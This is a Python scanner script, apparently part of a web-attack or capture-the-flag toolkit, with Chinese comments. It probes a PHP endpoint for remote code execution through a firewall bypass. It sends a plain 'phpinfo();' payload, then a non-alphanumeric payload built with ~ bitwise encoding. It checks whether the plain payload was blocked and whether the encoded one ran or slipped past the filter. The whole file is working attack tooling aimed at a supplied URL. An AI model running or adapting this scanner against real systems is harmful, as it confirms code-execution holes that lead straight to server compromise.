#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""noalnum_scan.py —— 无字母数字 RCE 扫描：对比被 WAF 拦的普通 payload 与 ~ 编码 payload。"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from wc import *  # noqa: F401,F403
from noalnum_common import payload_call  # noqa: E402

BLOCK_WORDS = ("waf", "拦截", "禁止", "blocked", "非法", "不允许", "forbidden", "not allowed")


def blocked(text):
    low = (text or "").lower()
    return any(w in low for w in BLOCK_WORDS)


def main():
    ap = common_parser("无字母数字 RCE 扫描：~ 位运算编码绕过检测")
    a = ap.parse_args()
    url = a.url
    param = pick_param(url, a.param) or "code"
    hd = headers_from(a)
    steps = []
    # 1) 基线：普通 payload（含字母数字），通常会被 WAF 拦
    base_url = build_url(url, param, "phpinfo();")
    steps.append({"method": "GET", "url": base_url, "body": "", "headers": hd})
    bs, btext, _, _ = request(base_url, "GET", None, hd, a.timeout)
    base_blocked = blocked(btext)
    # 2) 无字母数字 payload
    pl = payload_call("phpinfo")
    req_url = build_url(url, param, pl)
    steps.append({"method": "GET", "url": req_url, "body": "", "headers": hd})
    status, text, _, _ = request(req_url, "GET", None, hd, a.timeout)
    hit = False
    ev = ""
    if status != 0:
        if "PHP Version" in text or "phpinfo" in text.lower():
            hit, ev = True, "无字母数字 payload 执行成功：%s" % text[:160].replace("\n", " ")
        elif base_blocked and not blocked(text) and text.strip() != btext.strip():
            hit, ev = True, "普通 payload 被拦，无字母数字 payload 未拦：%s" % text[:160].replace("\n", " ")
    obj = make_result("noalnum", url, param, pl, ev or "无字母数字 payload 未触发执行/未绕过 WAF",
                      flag="", ok=hit, steps=steps)
    write_result(a, obj)
    return 0


if __name__ == "__main__":
    sys.exit(main())
